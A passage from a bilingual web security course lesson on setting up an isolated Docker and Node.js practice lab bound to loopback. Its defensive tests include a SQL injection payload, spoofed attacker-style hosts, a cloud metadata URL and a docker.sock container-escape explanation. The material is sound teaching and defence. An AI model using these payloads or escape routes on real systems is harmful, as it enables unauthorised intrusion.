    const verdict = assertInLabScope(target);
    const tag = verdict.allowed ? '[ALLOW]' : '[BLOCK]';
    console.log(tag + ' ' + target + ' -&gt; ' + verdict.reason);
  }
}</code></pre>
<div class="out">Naive startsWith("http://127.0.0.1") on spoofed URL -&gt; true

[ALLOW] http://127.0.0.1:3000/#/score-board -&gt; Approved local lab target (127.0.0.1:3000)
[ALLOW] http://localhost:18510/api/search?q=Apple -&gt; Approved local lab target (localhost:18510)
[ALLOW] http://127.0.0.1:8080/WebGoat -&gt; Approved local lab target (127.0.0.1:8080)
[BLOCK] http://127.0.0.1.evil.example:3000/api/search -&gt; Non-loopback host blocked: 127.0.0.1.evil.example
[BLOCK] http://localhost@evil.example:3000/api/search -&gt; Credentials in URL authority are forbidden
[BLOCK] http://0.0.0.0:3000/ -&gt; Non-loopback host blocked: 0.0.0.0
[BLOCK] http://192.168.1.10:3000/ -&gt; Non-loopback host blocked: 192.168.1.10
[BLOCK] http://169.254.169.254/latest/meta-data/ -&gt; Non-loopback host blocked: 169.254.169.254</div>
<p><em>Why these exact hosts and ports?</em> In <code>isAllowedLabPort</code>, ports <code>3000</code> and <code>8080</code> match OWASP Juice Shop and OWASP WebGoat, while the range <code>18500–18599</code> is reserved for the local demos in this course (such as <code>18510</code> in Demo 1 and <code>18520</code> in the Spring Boot example below). In <code>ALLOWED_LOOPBACK_HOSTS</code>, <code>[::1]</code> is the IPv6 loopback address (the IPv6 equivalent of <code>127.0.0.1</code>); JavaScript's <code>new URL('http://[::1]:3000/').hostname</code> preserves the square brackets and returns <code>'[::1]'</code> rather than <code>'::1'</code>, so the allowlist stores <code>'[::1]'</code> to match it cleanly.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — checking URL allowlists with <code>url.startsWith('http://127.0.0.1')</code> or <code>url.includes('localhost')</code>.</strong> Look at line 1 of the output above: <code>http://127.0.0.1.evil.example:3000/api/search</code> starts with <code>http://127.0.0.1</code>, and <code>http://localhost@evil.example:3000</code> treats <code>localhost</code> as a URL username while connecting to <code>evil.example</code>! This exact string-prefix bug shows up constantly in real SSRF defenses too (Chapter 6). Always parse URLs with the standard <code>new URL(rawUrl)</code> parser and validate exact <code>protocol</code>, empty <code>username</code>/<code>password</code>, exact <code>hostname</code>, and <code>port</code>.</p></div>

<h4>Step 4 — Lock every safety rule and patch with automated tests</h4>
<p>Save <code>chay/sec-0-1-phong-thi-nghiem/04-test-phong-lab.mjs</code> and execute <code>node --test --test-reporter=spec chay/sec-0-1-phong-thi-nghiem/04-test-phong-lab.mjs</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// 04-test-phong-lab.mjs — Automated tests verifying lab isolation, scope guard, and mini-lab patches.</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import { createMiniLab } from './01-mini-lab-co-lo.mjs';
import { auditLabContainer } from './02-kiem-cau-hinh-lab.mjs';
import { assertInLabScope } from './03-luat-pham-vi-an-toan.mjs';

test('patched mini-lab blocks SQL injection while keeping normal search working', async () =&gt; {
  const lab = createMiniLab({ hardened: true });
  try {
    const normalRes = await lab.handle(new Request('http://127.0.0.1:18510/api/search?q=Apple'));
    const normalBody = await normalRes.json();
    assert.equal(normalRes.status, 200);
    assert.equal(normalBody.count, 1);
    assert.equal(normalBody.items[0].name, 'Apple Juice');

    const sqliUrl = 'http://127.0.0.1:18510/api/search?q=' + encodeURIComponent("' OR 1=1--");
    const sqliRes = await lab.handle(new Request(sqliUrl));
    const sqliBody = await sqliRes.json();
    assert.equal(sqliRes.status, 200);
    assert.equal(sqliBody.count, 0);
  } finally {
    lab.close();
  }
});

test('patched mini-lab disables leftover /api/debug/config endpoint', async () =&gt; {
  const lab = createMiniLab({ hardened: true });
  try {
    const res = await lab.handle(new Request('http://127.0.0.1:18510/api/debug/config'));
    assert.equal(res.status, 404);
  } finally {
    lab.close();
  }
});

test('lab container audit catches exposed port and docker.sock mount, passes safe config', () =&gt; {
  const unsafe = auditLabContainer({
    ports: ['3000:3000'],
    volumes: ['/var/run/docker.sock:/var/run/docker.sock'],
    privileged: false,
    capDrop: [],
    noNewPrivileges: false,
    memoryLimit: null,
    pidsLimit: null,
  });
  assert.equal(unsafe.safe, false);
  const rules = unsafe.findings.map((f) =&gt; f.rule);
  assert.ok(rules.includes('LOOPBACK_ONLY'));
  assert.ok(rules.includes('NO_DANGEROUS_MOUNTS'));

  const safe = auditLabContainer({
    ports: ['127.0.0.1:3000:3000'],
    volumes: [],
    privileged: false,
    capDrop: ['ALL'],
    noNewPrivileges: true,
    memoryLimit: '512m',
    pidsLimit: 256,
  });
  assert.equal(safe.safe, true);
  assert.equal(safe.findings.length, 0);
});

test('scope guard allows local lab targets and blocks spoofed, LAN, and cloud metadata hosts', () =&gt; {
  assert.equal(assertInLabScope('http://127.0.0.1:3000/#/score-board').allowed, true);
  assert.equal(assertInLabScope('http://localhost:18510/api/search').allowed, true);
  assert.equal(assertInLabScope('http://127.0.0.1.evil.example:3000/').allowed, false);
  assert.equal(assertInLabScope('http://localhost@evil.example:3000/').allowed, false);
  assert.equal(assertInLabScope('http://169.254.169.254/latest/meta-data/').allowed, false);
  assert.equal(assertInLabScope('http://192.168.1.10:3000/').allowed, false);
});</code></pre>
<div class="out">✔ patched mini-lab blocks SQL injection while keeping normal search working (13.772875ms)
✔ patched mini-lab disables leftover /api/debug/config endpoint (0.302292ms)
✔ lab container audit catches exposed port and docker.sock mount, passes safe config (0.154709ms)
✔ scope guard allows local lab targets and blocks spoofed, LAN, and cloud metadata hosts (0.118375ms)
ℹ tests 4
ℹ suites 0
ℹ pass 4
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 74.5865</div>

<h3>On the Spring Boot / Java side: OWASP WebGoat and locking down a lab profile</h3>
<p>If you are also studying <a href="/courses/spring-boot">Spring Boot</a> for your upcoming internship, two practical points map straight onto what you just built in Node.js:</p>
<ol>
  <li><strong>Java vulnerable lab companion — OWASP WebGoat:</strong> you can launch it locally with <code>docker run --rm -p 127.0.0.1:8080:8080 --cap-drop=ALL --security-opt=no-new-privileges --memory=1g --pids-limit=256 webgoat/webgoat</code> (keeping the exact same <code>127.0.0.1:</code> binding!) and open <code>http://127.0.0.1:8080/WebGoat</code> to practice Java/Spring vulnerabilities interactively. <em>(Illustrative command, not tested during this lesson's run; if the JVM hits OOM or process/thread limits on your machine, raise <code>--memory</code> and <code>--pids-limit</code>. Also note that the <code>webgoat/webgoat</code> image bundles the companion WebWolf service on port <code>9090</code> — leave port <code>9090</code> unpublished, or if a challenge needs it, bind it explicitly as <code>127.0.0.1:9090:9090</code>.)</em></li>
  <li><strong>Keeping lab/debug routes out of production in Spring Boot:</strong> Spring Boot offers <strong>Spring Profiles</strong> (configuration sets activated per environment, such as <code>lab</code> vs. <code>prod</code>). Putting <code>@Profile("lab")</code> on a controller class tells Spring: <em>only instantiate and register this bean when the active profile is literally <code>lab</code></em> — in production, the route does not even exist in memory. Just as critical, never set <code>management.endpoints.web.exposure.include=*</code> in production because Spring Boot Actuator exposes sensitive endpoints like <code>/actuator/env</code> and <code>/actuator/heapdump</code> (the Java cousin of our leaked <code>/api/debug/config</code> route!).</li>
</ol>
<p><em>(The Java/properties snippet below is for illustration — not executed in this lesson's Node demo folder; it enforces the exact same loopback and debug-route isolation shown in Demo 1.)</em></p>
<pre><code class="language-java"><span class="tok-comment">// application-lab.properties: bind strictly to loopback &amp; expose only health</span>
<span class="tok-comment">// server.address=127.0.0.1</span>
<span class="tok-comment">// server.port=18520</span>
<span class="tok-comment">// management.endpoints.web.exposure.include=health</span>

import org.springframework.context.annotation.Profile;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RestController;
import java.util.Map;

<span class="tok-comment">// @Profile("lab") guarantees this controller is NEVER registered when running with "prod"</span>
@Profile("lab")
@RestController
public class LabDebugController {

  @GetMapping("/api/lab/status")
  public Map&lt;String, String&gt; status() {
    return Map.of("mode", "local-lab-only", "bind", "127.0.0.1");
  }
}</code></pre>

<h3>How companies do this in practice</h3>
<p>Professional engineering teams follow the exact same isolation mindset at scale — you will see these practices immediately when you start your OJT:</p>
<ul>
  <li><strong>Isolated ephemeral environments:</strong> instead of testing on production or sharing one messy staging box, CI pipelines spin up short-lived preview environments per pull request, seeded with <strong>synthetic data</strong> (never production customer dumps), and destroy them automatically when the PR merges.</li>
  <li><strong>Private access gates:</strong> internal staging and QA apps sit behind corporate VPN or SSO authentication (Zero Trust access — a separate, optional follow-up course, <a href="/courses/network-security">Network Security &amp; Zero Trust</a>, covers this in depth if you want to study it later) rather than sitting open on public IPs.</li>
  <li><strong>Container vs. VM boundary awareness:</strong> a <strong>Virtual Machine (VM)</strong> runs its own isolated guest OS kernel on top of a hypervisor, whereas <strong>Docker containers share the host OS kernel</strong> via Linux namespaces and cgroups. That makes containers fast and lightweight, but means kernel bugs, <code>--privileged</code>, or a mounted <code>docker.sock</code> can allow a <strong>container escape</strong> onto the host. For untrusted malware or unknown exploit binaries, security teams use dedicated VMs or microVMs rather than plain containers (covered in a separate, optional later course, <a href="/courses/cloud-container-security">Cloud, Container &amp; Kubernetes Security</a>).</li>
  <li><strong>Container network nuance (<code>host.docker.internal</code> &amp; SSRF):</strong> inside a Docker container, processes may still be able to reach sibling containers on the same bridge network, <code>host.docker.internal</code> on Docker Desktop, or cloud metadata (<code>169.254.169.254</code>) if deployed on a cloud VM — another reason we never run vulnerable lab apps on a VPS and why we study SSRF thoroughly in <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Lesson 6.1</a>.</li>
  <li><strong>Formal Rules of Engagement (RoE) and testing modes:</strong> before any internal security review or external pentest starts, teams sign a written scope document defining exact domains, IP ranges, allowed testing hours, out-of-scope destructive tests (like DoS), and emergency contacts. Assessments are classified as <strong>Black-box</strong> (no source code or internal docs), <strong>Grey-box</strong> (test accounts + architecture docs, most common for web apps), or <strong>White-box</strong> (full source code and config access — what you do as a developer reviewing your own repo!).</li>
</ul>

<h3>What interviewers will ask</h3>
<ol>
  <li><strong>"What is the difference between <code>docker run -p 3000:3000</code> and <code>docker run -p 127.0.0.1:3000:3000</code>, and why doesn't <code>ufw deny 3000</code> protect a Linux server running the first command?"</strong><br>
  <em>Crisp answer:</em> Without an IP prefix, <code>-p 3000:3000</code> binds <code>0.0.0.0:3000</code> (every network interface, including LAN and public IP). On Linux, Docker Engine inserts forwarding rules directly into the <code>iptables</code>/<code>nftables</code> <code>DOCKER</code> chain before UFW's standard rules, so UFW does not block traffic to published Docker ports. Specifying <code>-p 127.0.0.1:3000:3000</code> restricts access strictly to the local loopback interface.</li>
  <li><strong>"How does Docker container isolation differ from a Virtual Machine, and why is mounting <code>/var/run/docker.sock</code> into an app container dangerous?"</strong><br>
  <em>Crisp answer:</em> A VM virtualizes hardware and runs a separate OS kernel, while Docker containers share the host's Linux kernel and isolate processes using namespaces and cgroups. Mounting <code>/var/run/docker.sock</code> gives any process inside the container direct access to the Docker daemon API, allowing an attacker who achieves RCE in the app to launch a new privileged container with the host root directory mounted — effectively full root compromise of the host machine.</li>
  <li><strong>"You want to practice finding vulnerabilities, or you accidentally spot a security flaw on a real company's website. How do you handle both safely and legally?"</strong><br>
  <em>Crisp answer:</em> Practice exclusively on local self-hosted vulnerable apps bound to <code>127.0.0.1</code> (such as OWASP Juice Shop or WebGoat), official learning sandboxes (PortSwigger Academy), or programs with explicit written scope (Bug Bounty / VDP). If I accidentally notice a flaw on a real website, I stop probing immediately without extracting data or testing extra payloads, and report only what I already observed through the organization's official security contact.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
  <li><strong>Run all four lab scripts locally:</strong> run <code>node chay/sec-0-1-phong-thi-nghiem/01-mini-lab-co-lo.mjs</code>, <code>02-kiem-cau-hinh-lab.mjs</code>, <code>03-luat-pham-vi-an-toan.mjs</code>, and <code>node --test --test-reporter=spec chay/sec-0-1-phong-thi-nghiem/04-test-phong-lab.mjs</code>. Confirm you see <code>LAB_FLAG{hidden_item_exposed}</code> appear in Mode 1, disappear in Mode 2, and <code>4/4</code> tests pass.</li>
  <li><strong>Extend the Docker Safety Auditor:</strong> in <code>chay/sec-0-1-phong-thi-nghiem/02-kiem-cau-hinh-lab.mjs</code>, add a 7th rule inside <code>auditLabContainer(config)</code> that emits a <code>CRITICAL</code> finding named <code>NO_HOST_NETWORK</code> whenever <code>config.networkMode === 'host'</code> (because <code>--network=host</code> removes container network isolation completely).</li>
  <li><strong>Add a 5th regression test:</strong> in <code>chay/sec-0-1-phong-thi-nghiem/04-test-phong-lab.mjs</code>, add a <code>test(...)</code> case passing <code>networkMode: 'host'</code> to <code>auditLabContainer</code> and asserting <code>result.safe === false</code> and <code>rules.includes('NO_HOST_NETWORK')</code>.</li>
  <li><strong>Verify the Scope Guard edge case:</strong> call <code>assertInLabScope</code> on one extra URL of your choice (for example <code>http://[::1]:3000/</code> vs. <code>file:///etc/passwd</code>) inside your test or script and check why each is allowed or blocked.</li>
  <li><strong>(Optional, if Docker Desktop is installed):</strong> launch OWASP Juice Shop using the hardened <code>docker run</code> command above with <code>-p 127.0.0.1:3000:3000</code>, confirm <code>docker ps</code> prints <code>127.0.0.1:3000-&gt;3000/tcp</code>, open <code>http://127.0.0.1:3000/#/score-board</code> in your browser, and shut the container down cleanly with <code>Ctrl+C</code>.</li>
</ol>
<p><strong>Done when:</strong> running <code>node --test --test-reporter=spec chay/sec-0-1-phong-thi-nghiem/04-test-phong-lab.mjs</code> reports <code>tests 5</code>, <code>pass 5</code>, <code>fail 0</code>, and if you launched Juice Shop in Docker, <code>docker ps</code> shows no leftover vulnerable container running after you stop it.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Loopback (<code>127.0.0.1</code>)</span><span class="v">A host-internal virtual network interface reachable only from the same machine, never from Wi-Fi LAN or the public Internet.</span></div>
  <div class="kv"><span class="k">Wildcard bind (<code>0.0.0.0</code>)</span><span class="v">Listening on every network interface of a machine; Docker's default when you write <code>-p 3000:3000</code> without an IP prefix.</span></div>
  <div class="kv"><span class="k">OWASP Juice Shop</span><span class="v">Official OWASP flagship deliberately vulnerable Node.js/Express/Angular shop with a built-in Score Board for legal local practice.</span></div>
  <div class="kv"><span class="k">Linux Capabilities</span><span class="v">Fine-grained root-level kernel privileges in Linux; dropping them with <code>--cap-drop=ALL</code> shrinks what a compromised container can do.</span></div>
  <div class="kv"><span class="k">Container escape</span><span class="v">Breaking out of a container's isolation to access the host OS — commonly enabled by <code>--privileged</code> or mounting <code>/var/run/docker.sock</code>.</span></div>
  <div class="kv"><span class="k">Rules of Engagement (RoE) / Scope</span><span class="v">Written rules defining exactly which hosts, ports, and techniques are legally authorized during a security test.</span></div>
  <div class="kv"><span class="k">Synthetic data</span><span class="v">100% fake generated seed data used in dev and lab environments so real user records are never exposed during testing.</span></div>
  <div class="kv"><span class="k">White-box / Grey-box / Black-box</span><span class="v">Three levels of tester knowledge: full source code access (white-box), partial docs/accounts (grey-box), or zero internal knowledge (black-box).</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>A dedicated local security lab is your software fume hood: it lets you see attacks happen, reproduce real project bugs safely (like the student MinIO and Socket.IO lab catches), and verify patches without risking real users.</li>
  <li>Always publish Docker lab ports explicitly with <code>-p 127.0.0.1:3000:3000</code> — omitting <code>127.0.0.1:</code> binds <code>0.0.0.0</code>, exposes your lab on LAN Wi-Fi, and bypasses UFW on Linux.</li>
  <li>Harden every vulnerable container with <code>--rm</code>, <code>--cap-drop=ALL</code>, <code>--security-opt=no-new-privileges</code>, <code>--memory</code>, <code>--pids-limit</code>, and zero host mounts (never mount <code>docker.sock</code> or <code>$HOME</code>).</li>
  <li>Never deploy OWASP Juice Shop, WebGoat, or any intentionally vulnerable app onto a public VPS, and never populate a lab with real passwords or production user data.</li>
  <li>Validate lab target URLs with <code>new URL()</code> checking exact <code>protocol</code>, empty credentials, exact loopback <code>hostname</code>, and approved <code>port</code> — never with <code>startsWith()</code>.</li>
  <li>Practice strictly on <code>127.0.0.1</code>, authorized learning sandboxes, or targets with written scope; in Spring Boot, keep lab controllers behind <code>@Profile("lab")</code> and never expose <code>management.endpoints.web.exposure.include=*</code> in production.</li>
</ul>

<a class="link-card" href="https://owasp.org/www-project-juice-shop/" target="_blank" rel="noopener">
  <span class="lc-ico">🧃</span>
  <span class="lc-body"><span class="lc-title">OWASP Juice Shop — Official Project Page</span><span class="lc-sub">Overview, official documentation, and safe local setup instructions for the flagship Node.js/Express vulnerable web app.</span></span>
</a>
<a class="link-card" href="https://github.com/juice-shop/juice-shop" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">OWASP Juice Shop — Official GitHub Repository</span><span class="lc-sub">Source code, Docker run options, and release tags for running Juice Shop safely on 127.0.0.1.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Docker_Security_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">OWASP Docker Security Cheat Sheet</span><span class="lc-sub">Reference rules for capability dropping, no-new-privileges, resource limits, and why docker.sock must never be mounted into untrusted containers.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy</span><span class="lc-sub">Free, authorized online browser labs covering SQLi, XSS, SSRF, access control, and more with zero local setup.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Next lesson: 0.2 — Threat modelling in 20 minutes</span><span class="lc-sub">Now that your lab is ready, learn how to spot assets, attack surfaces, and STRIDE threats before writing code.</span></span>
</a>
<a class="link-card" href="/courses/docker">
  <span class="lc-ico">📚</span>
  <span class="lc-body"><span class="lc-title">Optional further reading: Docker course</span><span class="lc-sub">Dive deeper into images, containers, port mapping, volumes, and Docker Compose whenever you want a full refresher.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Mục 0 · Bài 0.1 · Phòng thí nghiệm an toàn</span>
<h2>Dựng phòng thí nghiệm an toàn trong Docker trước khi chạy bất kỳ phép thử tấn công nào</h2>
<p class="lead">Đọc lý thuyết về SQL injection hay phân quyền hỏng mà chưa từng tự tay gửi thử một payload (chuỗi dữ liệu thử nghiệm/khai thác) cũng giống như học bơi qua sách trên bờ: kiến thức sẽ trôi sạch chỉ sau một tuần. Thế nhưng, đem payload đi thử lên một trang web thật không phải của mình — hoặc thậm chí lên chính con VPS (Virtual Private Server — máy chủ riêng ảo) đang chạy sản phẩm thật của bạn — lại có thể vi phạm pháp luật hoặc làm lộ dữ liệu người dùng thật. Trong bài này, bạn sẽ dựng một phòng thí nghiệm cục bộ cô lập trên <code>127.0.0.1</code> bằng <strong>OWASP Juice Shop</strong> chạy trong Docker đã tăng cứng kèm một <strong>Mini Lab</strong> thuần Node.js không cần Docker, đồng thời chốt bộ luật chơi an toàn áp dụng cho toàn bộ các chương còn lại của khoá học.</p>
<p>Ở <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Bắt đầu tại đây (1/2)</a> và <a href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">Bắt đầu tại đây (2/2)</a>, bạn đã có mô hình tư duy 5 lớp và xem các vụ lộ lọt có thật. Ngay sau bài này, bạn sẽ tập mô hình hoá mối đe doạ trong 20 phút ở <a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">Bài 0.2</a>, hoàn tất Mục 0 ở <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3</a>, và mang đúng quy trình phòng thí nghiệm này đi xuyên suốt Chương 1–11.</p>

<h3>Vì sao cần phòng thí nghiệm riêng — hình ảnh tủ hút thí nghiệm và bài học từ dự án sinh viên thật</h3>
<p>Hãy tưởng tượng một sinh viên hoá học muốn quan sát phản ứng của hoá chất dễ cháy. Bạn không bao giờ pha thử ngay trên bàn ăn ở nhà (con VPS đang chạy web thật) hay ném sang sân nhà hàng xóm (web của người khác). Bạn làm việc bên trong <strong>tủ hút thí nghiệm (fume hood)</strong>: một buồng kính kín có hệ thống thông gió riêng, dùng mẫu thử giả, và làm xong thì rửa sạch hoàn toàn. Một phòng thí nghiệm bảo mật chạy trong Docker trên máy cá nhân chính là chiếc tủ hút đó cho lập trình viên web.</p>
<p>Phòng thí nghiệm cục bộ không chỉ để "tập phá" theo bài giảng. Trong công việc backend hằng ngày, đây chính là nơi bạn <strong>tái hiện (reproduce)</strong> một lỗ hổng nghi ngờ, chứng minh nó thật sự xảy ra, viết bản vá, rồi chạy test tự động xác nhận lỗ hổng đã bị khoá — mà tuyệt đối không chạm vào dữ liệu người dùng thật.</p>
<div class="note-ct"><strong>Hai bài học thật từ một dự án sinh viên đang chạy thực tế:</strong>
<ul>
  <li><strong>Sự cố A (14/11/2026 — lỗi tải tệp qua URL ký sẵn trên object storage):</strong> Hai luồng tải tệp ký nguyên kiểu tệp <code>Content-Type</code> do phía client tự khai (cho phép tải lên tệp nội dung chủ động như HTML/SVG/JS vào chung kho lưu trữ tên miền media), và tuyến hoàn tất tải lên (<code>complete</code>) chấp nhận mã khoá (<code>key</code>) video thuộc về người dùng khác. Cả hai lỗ hổng đều được phát hiện và tái hiện an toàn trong một <strong>phòng lab MinIO cục bộ</strong> trước khi ghi nhận bất kỳ dấu hiệu khai thác nào ngoài thực tế, sau đó được vá triệt để và khoá bằng bộ test phân quyền tự động.</li>
  <li><strong>Sự cố B (13/11/2026 — rò trạng thái hoạt động tới người đã bị chặn):</strong> Khi người dùng A chặn người dùng B giữa phiên đang mở rồi đóng ứng dụng, B vẫn nhận được sự kiện "A vừa offline" vì hàm xử lý ngắt kết nối dùng lại danh sách người nhận đã lưu tạm (cache) từ lúc mới kết nối. Lỗ hổng quyền riêng tư này cũng được bắt ra nhờ <strong>dựng lại kịch bản trong phòng lab Socket.IO cục bộ</strong>, rồi vá bằng cách kiểm lại quyền ngay lúc ngắt kết nối kèm unit test.</li>
</ul>
<p>Bạn thấy điểm chung không? Có một phòng thí nghiệm cục bộ gọn nhẹ giúp bạn tự tìm và vá lỗ hổng <em>trước khi</em> kẻ xấu kịp nhìn thấy.</p>
</div>

<p>Mọi chương từ Chương 1 (Injection) tới Chương 11 (Dự án cuối khoá) đều đi theo đúng vòng lặp thực hành 5 bước trong phòng thí nghiệm cục bộ này:</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1 · Dựng sạch</span><span class="lz-t">Khởi chạy mục tiêu cục bộ</span><span class="lz-d">Chạy ứng dụng cố ý có lỗ hổng chỉ lắng nghe trên <code>127.0.0.1</code>, dùng dữ liệu giả và không chạm tới tệp trên máy thật.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2 · Quan sát</span><span class="lz-t">Xem luồng bình thường trước</span><span class="lz-d">Mở DevTools trình duyệt hoặc chạy <code>curl</code> để nhìn rõ request (yêu cầu), cookie, header và JSON trả về bình thường trước khi thử phá.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3 · Thử phá</span><span class="lz-t">Tái hiện lỗ hổng tận mắt</span><span class="lz-d">Gửi payload kiểm thử có kiểm soát tới <code>127.0.0.1</code> để thấy tận mắt <em>vì sao</em> lỗi xảy ra.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4 · Vá gốc</span><span class="lz-t">Sửa nguyên nhân trong mã nguồn</span><span class="lz-d">Thay nối chuỗi SQL, bổ sung kiểm tra quyền sở hữu hoặc tắt tuyến debug bị bỏ quên bằng chốt chặn phía máy chủ.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 5 · Khoá &amp; dọn</span><span class="lz-t">Chạy test hồi quy rồi huỷ lab</span><span class="lz-d">Chạy test tự động chứng minh payload cũ đã bị chặn, rồi xoá gọn container (<code>--rm</code> / <code>docker compose down</code>).</span></div>
</div>

<p>Bạn không bị bó buộc vào duy nhất một ứng dụng thử. Tuỳ lúc bạn đang bật Docker, muốn tập trên đúng nền Node.js hay muốn thực hành thêm bên Spring Boot / Java, có 4 môi trường luyện tập hợp pháp bổ trợ cho nhau:</p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Mini-Lab Node.js cục bộ (dùng trực tiếp trong từng bài)</div><div class="lz-nsub">Các kịch bản tự chứa nhỏ gọn chạy thẳng trên Node.js 22.13+ với <code>node:sqlite</code> và <code>node:test</code> có sẵn. Không cần Docker hay <code>npm install</code>, vòng lặp phá–vá–test tức thì.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">OWASP Juice Shop (Docker trên <code>127.0.0.1:3000</code>)</div><div class="lz-nsub">Ứng dụng bán hàng cố ý có lỗ hổng nổi tiếng nhất của OWASP, viết bằng Node.js, Express, Angular (TypeScript) và SQLite — rất sát với bộ công nghệ JavaScript/TypeScript bạn đang học.</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">OWASP WebGoat (Docker trên <code>127.0.0.1:8080</code>)</div><div class="lz-nsub">Ứng dụng thực hành có hướng dẫn của OWASP viết bằng Java / Spring Boot — bạn đồng hành lý tưởng khi bạn muốn xem lỗ hổng injection, phân quyền hay JWT trong hệ sinh thái Spring.</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">PortSwigger Web Security Academy (lab trực tuyến miễn phí)</div><div class="lz-nsub">Hệ thống lab chạy trong sandbox (hộp cát cô lập) trên đám mây do tác giả Burp Suite cung cấp hợp pháp — không cần cài gì trên máy, cực hay để luyện sâu thêm từng chủ đề song song khoá này.</div></div></div>
</div>

<table>
  <thead>
    <tr><th>Môi trường luyện tập</th><th>Công nghệ nền</th><th>Cần Docker?</th><th>Phù hợp nhất khi nào</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Mini-Lab Node.js của khoá</strong></td><td>Node.js 22.13+ (<code>node:sqlite</code>, <code>node:crypto</code>, <code>node:test</code>)</td><td>Không</td><td>Đọc từng dòng code lỗi, tự tay sửa tận gốc và viết test hồi quy ngay lập tức</td></tr>
    <tr><td><strong>OWASP Juice Shop</strong></td><td>Node.js, Express, Angular, SQLite</td><td>Khuyên dùng</td><td>Khám phá một SPA (Single-Page Application — ứng dụng web một trang) + REST API hoàn chỉnh, soi DevTools và giải thử thách trên bảng điểm</td></tr>
    <tr><td><strong>OWASP WebGoat</strong></td><td>Java, Spring Boot</td><td>Khuyên dùng</td><td>Luyện tập lỗ hổng trong hệ sinh thái Java / Spring Boot</td></tr>
    <tr><td><strong>PortSwigger Academy</strong></td><td>Sandbox trực tuyến (trình duyệt)</td><td>Không</td><td>Luyện thêm bài tập chuyên sâu về SQLi, XSS, SSRF, CSRF, JWT và phân quyền</td></tr>
  </tbody>
</table>

<h3>Dựng OWASP Juice Shop an toàn trong Docker</h3>
<p><strong>OWASP Juice Shop</strong> là dự án mã nguồn mở chủ lực (flagship project) của tổ chức OWASP Foundation. Nhìn bề ngoài, nó giống hệt một website thương mại điện tử bán nước ép hiện đại (có tìm kiếm sản phẩm, đánh giá, đăng nhập, giỏ hàng, thanh toán và API quản trị), xây dựng bằng <strong>Node.js, Express, Angular và SQLite</strong>. Nhưng bên dưới, nhóm tác giả đã cố ý cài sẵn hàng chục lỗ hổng thực tế phủ hầu hết các nhóm của OWASP Top 10 (nhãn theo bản 2021) — từ SQL injection, XSS tới phân quyền hỏng, tải tệp thiếu an toàn và lộ đường dẫn nội bộ — đi kèm một trang <strong>Score Board (bảng điểm thử thách)</strong> tích hợp sẵn và chế độ gợi ý từng bước (<em>Hacking Instructor — hướng dẫn viên thực hành</em>).</p>
<p>Trước khi gõ bất kỳ lệnh <code>docker run</code> nào, bạn bắt buộc phải hiểu rõ một khái niệm mạng quyết định phòng lab của bạn là "an toàn tuyệt đối" hay "mời gọi cả quán cà phê vào phá máy": <strong>gắn vòng lặp nội bộ — loopback bind (<code>127.0.0.1</code>)</strong> khác hoàn toàn với <strong>gắn mọi giao diện mạng — wildcard bind (<code>0.0.0.0</code>)</strong>.</p>
<ul>
  <li><strong><code>127.0.0.1</code> (giao diện loopback — vòng lặp nội bộ):</strong> một card mạng ảo chỉ tồn tại <em>bên trong chính máy tính của bạn</em>. Gói tin gửi tới <code>127.0.0.1</code> không bao giờ đi ra card Wi-Fi hay dây mạng. Hãy liên tưởng đến việc khoá chặt cửa phòng ký túc xá, chỉ có một mình bạn ngồi trong phòng chạm được vào bàn học.</li>
  <li><strong><code>0.0.0.0</code> (wildcard bind — lắng nghe trên mọi card mạng):</strong> báo hệ điều hành chấp nhận kết nối từ <em>tất cả</em> các giao diện mạng — gồm loopback, Wi-Fi nội bộ (LAN), Ethernet, VPN và cả địa chỉ IP công cộng nếu chạy trên VPS. Trong Docker, khi bạn gõ <code>-p 3000:3000</code> mà không ghi IP phía trước, Docker mặc định mở <code>0.0.0.0:3000</code> (và thường cả IPv6 <code>:::3000</code>). Giống như bạn mở toang cửa phòng ra cả hành lang.</li>
</ul>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-0-1-phong-thi-nghiem-a1.webp" alt="Minh hoạ đối chiếu một container cố ý có lỗ hổng mở cửa ra mạng công cộng ở bên trái với một container được bọc trong vòm cách ly vòng lặp nội bộ chỉ kết nối với đúng laptop của lập trình viên ở bên phải."></p>
